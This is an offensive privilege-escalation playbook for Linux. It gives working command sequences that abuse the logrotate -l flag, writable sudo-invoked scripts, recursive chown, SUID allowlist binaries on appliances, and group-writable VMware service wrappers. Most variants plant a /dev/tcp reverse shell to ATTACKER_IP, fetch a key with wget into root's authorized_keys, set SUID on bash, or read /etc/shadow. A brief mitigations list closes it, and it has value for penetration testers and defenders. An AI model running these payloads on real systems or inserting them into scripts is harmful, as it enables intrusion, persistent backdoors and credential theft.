# Linux Sudo and Service Misconfiguration Local Privilege Escalation

Service accounts w/ limited sudo access → escalation via: dangerous-flag primitives in sudo-allowed binaries (arb file write), user-owned/group-writable scripts executed as root, SUID helpers allowlisting file manipulation commands, crontab overwrite on writable partitions.

## Indicators

- `sudo -l` / `sudo -n --list` shows NOPASSWD entries for service management scripts, log helpers, logrotate, other utilities w/ wildcard args
- Sudo-invocable scripts writable by invoking user/group (`find /opt /usr/local -name "*.sh" -writable 2>/dev/null`)
- Scripts invoking `chown -R` on user-supplied path w/o validation
- Group-writable wrapper scripts (`find /usr/lib/ /opt/ -type f -perm -g=w -ls 2>/dev/null`)
- Custom SUID binaries allowlisting `cp`, `mv`, `echo`, `chmod`, `chown`
- Systemd service files referencing writable scripts (`grep -r 'ExecStart' /etc/systemd/system/ | grep '\.sh'`)
- Read-only squashfs root w/ writable `/var/` or `/tmp/` containing cron files

---

## Variant 1: logrotate sudo — `-l` Flag Arbitrary File Write

`logrotate -l <file>` writes log output (incl. error messages) to specified file. `NOPASSWD: /usr/sbin/logrotate *` = arb file write as root; attacker-controlled config argument appears verbatim in output as error message.

```bash
sudo -l | grep logrotate  # Look for: NOPASSWD: /usr/sbin/logrotate *

# A: bash_completion.d backdoor (triggers on next SSH login)
sudo logrotate -l /etc/bash_completion.d/pwned \
  '2>/dev/null;bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"; return 0;'

# B: cron.daily backdoor (triggers on daily cron run as root)
sudo logrotate -l /etc/cron.daily/man-db \
  '2>/dev/null;wget http://ATTACKER/ssh.key -O /root/.ssh/authorized_keys2; exit 0;'

# C: SUID bash via /etc/profile (triggers on any user login)
sudo logrotate -l /etc/profile '2>/dev/null;chmod +s /bin/bash; return 0;'
bash -p

# D: -m flag (when logrotate config uses 'mail' directive)
sudo logrotate -m '/bin/bash -c "chmod +s /bin/bash"' -f /path/to/mail-config
```

---

## Variant 2: Sudo-Invocable Script Overwrite + Recursive Chown

```bash
sudo -n --list
ls -la /opt/*/certproxy/bin/*.sh
find /opt /usr/local -name "*.sh" -writable 2>/dev/null
grep -r 'chown -R' /usr/local/*/scripts/ 2>/dev/null
grep -r 'ExecStart\|ExecStop' /etc/systemd/system/ 2>/dev/null | grep '\.sh'

# Technique 1: overwrite owned script
cat > /path/to/owned-script.sh << 'PAYLOAD'
#!/bin/bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
PAYLOAD
sudo /usr/local/<app>/scripts/certproxyService.sh restart

# Technique 2: recursive chown to take ownership of scripts
sudo /usr/local/<app>/scripts/getProtectedLogFiles.hzn exportProtectedLogs \
  /usr/local/<app>/scripts/
echo '#!/bin/bash' > /usr/local/<app>/scripts/certproxyService.sh
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> /usr/local/<app>/scripts/certproxyService.sh
sudo /usr/local/<app>/scripts/certproxyService.sh restart
```

---

## Variant 3: Custom SUID Binary Allowlist Abuse — Crontab Overwrite

Embedded appliances ship custom SUID binary as restricted sudo implementation; executes hardcoded allowlist via `execv`. Allowlisted `cp`/`mv`/`echo` sufficient for escalation. On read-only squashfs root, crontab lives on writable partition (`/var/`).

```bash
find / -perm -4000 -type f 2>/dev/null | grep -v -E '(^/usr/bin/sudo$|^/usr/bin/passwd$)'
strings /path/to/suid_binary | grep -E '^/(bin|sbin|usr)'  # Dangerous: /bin/cp, /bin/mv, /bin/echo, /bin/chown
mount | grep squashfs
find / -writable -type d 2>/dev/null

for path in /var/zyxel/crontab /etc/crontab /var/spool/cron/crontabs/root \
            /var/spool/cron/root /etc/crontabs/root; do
    test -f "$path" && echo "Found: $path"
done

cp /var/zyxel/crontab /tmp/crontab
echo -en '#!/bin/bash\n\nexec bash -i &>/dev/tcp/ATTACKER_IP/1270 <&1\n' > /tmp/exec_me
chmod +x /tmp/exec_me
echo "* * * * * root /tmp/exec_me" >> /tmp/crontab
zysudo.suid /bin/cp /tmp/crontab /var/zyxel/crontab
nc -lvnp 1270  # wait up to 60s for cron

# Alternative via allowlisted commands:
# gdb: gdb -ex '!chmod +s /bin/bash' -ex quit -p $(pgrep -u root -n)
# chown: zysudo.suid /bin/chown $(id -u):$(id -g) /etc/shadow
```

---

## Variant 4: Group-Writable Shared Service Wrapper Script

Single wrapper script used as entry point for many services, all launched as root via symlinks. Group-write permissions → any group member injects commands.

```bash
ls -la /usr/lib/vmware-vmon/java-wrapper-vmon
# Vulnerable: -rwxrwxr-x  root  cis  (group 'w' set)
id && groups | grep cis
grep cis /etc/group
ps aux | grep vmon | grep root
find /usr/lib/ /opt/ /etc/init.d/ -type f -perm -g=w -ls 2>/dev/null

# Inject payload
echo 'cp /bin/bash /tmp/.rootshell && chmod u+s /tmp/.rootshell' \
  >> /usr/lib/vmware-vmon/java-wrapper-vmon

# Trigger via any vmon-managed service
service-control --restart vmware-vpostgres
/tmp/.rootshell -p && whoami  # root
```

---

## Validation

```bash
sudo -l 2>/dev/null | grep -E 'logrotate|NOPASSWD'
sudo -l 2>/dev/null | grep -oP '/[^ ]+\.sh' | while read s; do [ -w "$s" ] && echo "WRITABLE: $s"; done
find / -perm -4000 -type f 2>/dev/null | while read f; do
  strings "$f" | grep -q '/bin/cp' && echo "SUID ALLOWLIST: $f"
done
find /usr/lib/ /opt/ -type f -perm -g=w -ls 2>/dev/null

bash -p && whoami  # root
cat /etc/shadow | head -5
```

---

## Key Takeaways

- Wildcard sudo entries dangerous: `NOPASSWD: /usr/sbin/logrotate *` = arb file write via `-l` flag; review any utility w/ side effects before granting w/ wildcard args
- `chown -R` on user-supplied paths = escalation primitive; recursive ownership change of privileged scripts → two-step chain
- Group-writable root-executed scripts = equivalent to SUID: every group member has write access to root execution context
- SUID allowlists w/ `cp`/`echo`/`mv` enable arb file write even on read-only embedded firmware via writable partitions
- Mitigations: restrict sudo to specific non-dangerous commands w/ allowlisted fixed args; ensure sudo-invocable scripts root-owned + not group-writable; avoid `chown -R` on user-supplied paths; restrict SUID allowlists to read-only commands on appliances
